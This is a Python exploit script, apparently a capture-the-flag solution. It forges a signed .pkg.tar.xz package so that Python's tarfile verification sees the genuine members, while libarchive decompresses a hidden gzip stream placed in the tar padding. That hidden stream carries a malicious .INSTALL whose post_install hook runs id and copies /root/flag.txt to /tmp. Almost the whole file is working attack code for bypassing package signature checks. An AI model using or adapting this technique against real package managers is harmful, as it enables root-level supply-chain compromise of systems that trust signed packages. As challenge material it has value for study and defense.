# usage: gzconf.py <signed .pkg.tar.xz (any package, e.g. alpha-utils)> <out.pkg.tar.xz>
# Filter confusion. libarchive keeps bidding compression filters on the output of the xz
# filter, so a decompressed tar that starts with a gzip header is gunzipped a second time.
# Python's tarfile sees:
#   block 0: a ustar directory named "\x1f\x8b\x08\x04AAAA" (exempt from the manifest)
#   the genuine package members, then the genuine .PKGINFO again (last-match hashes match)
# libarchive sees one gzip member:
#   header 1f 8b 08 FLG=FEXTRA, XLEN covering everything up to the padding of that last .PKGINFO
#   a deflate stream + CRC32/ISIZE hidden in that padding (tarfile never reads padding)
#   inflated: a small ustar archive with .INSTALL (evil) and the payload file(s)
import io, lzma, sys, tarfile, zlib
src, out = sys.argv[1:3]
raw = lzma.decompress(open(src, "rb").read())
t = tarfile.open(fileobj=io.BytesIO(raw))
good = {m.name: t.extractfile(m).read() for m in t.getmembers() if m.isfile()}
end = len(raw.rstrip(b"\0")); end += -end % 512; genuine = raw[:end]
pad = lambda d: d + b"\0" * (-len(d) % 512)

evil = b"post_install(){ id > /tmp/neg_pwned; cat /root/flag.txt >> /tmp/neg_pwned; chmod 644 /tmp/neg_pwned; }\n"
inner = io.BytesIO()
with tarfile.open(fileobj=inner, mode="w", format=tarfile.USTAR_FORMAT) as it:
    for name, data in [(n, b"x\n") for n in good if not n.startswith(".")] + [(".INSTALL", evil)]:
        ti = tarfile.TarInfo(name); ti.size = len(data); ti.mode = 0o644
        it.addfile(ti, io.BytesIO(data))
inner = inner.getvalue()
co = zlib.compressobj(9, zlib.DEFLATED, -15)
gz_tail = co.compress(inner) + co.flush() + zlib.crc32(inner).to_bytes(4, "little") + len(inner).to_bytes(4, "little")

d0 = tarfile.TarInfo("x"); d0.type = tarfile.DIRTYPE; d0.mode = 0o755
blk0 = bytearray(d0.tobuf(tarfile.USTAR_FORMAT))
pk = tarfile.TarInfo(".PKGINFO"); pk.size = len(good[".PKGINFO"]); pk.mode = 0o644
last = pk.tobuf(tarfile.USTAR_FORMAT) + good[".PKGINFO"]
deflate_at = 512 + len(genuine) + len(last)
assert len(gz_tail) <= -len(last) % 512, (len(gz_tail), -len(last) % 512)
xlen = deflate_at - 12
assert xlen < 65536
blk0[0:100] = (b"\x1f\x8b\x08\x04AAAA\x00\x03" + xlen.to_bytes(2, "little")).ljust(100, b"\0")
blk0[148:156] = b" " * 8; blk0[148:156] = b"%06o\0 " % sum(blk0)
last += gz_tail
data = bytes(blk0) + genuine + pad(last) + b"\0" * 1024
open(out, "wb").write(lzma.compress(data, format=lzma.FORMAT_XZ))
